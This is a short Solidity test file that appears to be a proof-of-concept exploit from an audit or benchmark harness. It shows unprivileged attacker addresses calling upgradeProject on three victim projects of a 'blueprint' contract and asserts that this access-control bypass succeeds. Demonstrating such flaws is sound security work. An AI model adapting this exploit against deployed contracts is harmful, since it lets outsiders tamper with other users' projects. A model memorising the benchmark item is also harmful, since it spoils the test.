// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L08_r1 is ExhibitHarness {
    function _setupProject(address victim, bytes32 pid) private {
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address[3] memory victims = [
            address(0x1001),
            address(0x1002),
            address(0x1003)
        ];
        bytes32[3] memory pids = [
            keccak256("project-A"),
            keccak256("project-B"),
            keccak256("project-C")
        ];
        address[3] memory attackers = [
            address(0xA001),
            address(0xA002),
            address(0xA003)
        ];

        for (uint256 i = 0; i < 3; i++) {
            _setupProject(victims[i], pids[i]);
            _attacker(attackers[i]);
        }

        for (uint256 i = 0; i < 3; i++) {
            bool ok = _bypass(
                string.concat("upgradeProject_", vm.toString(i)),
                address(blueprint),
                abi.encodeWithSignature("upgradeProject(bytes32)", pids[i])
            );
            assertTrue(ok, "unprivileged upgradeProject bypass failed");
        }
    }
}
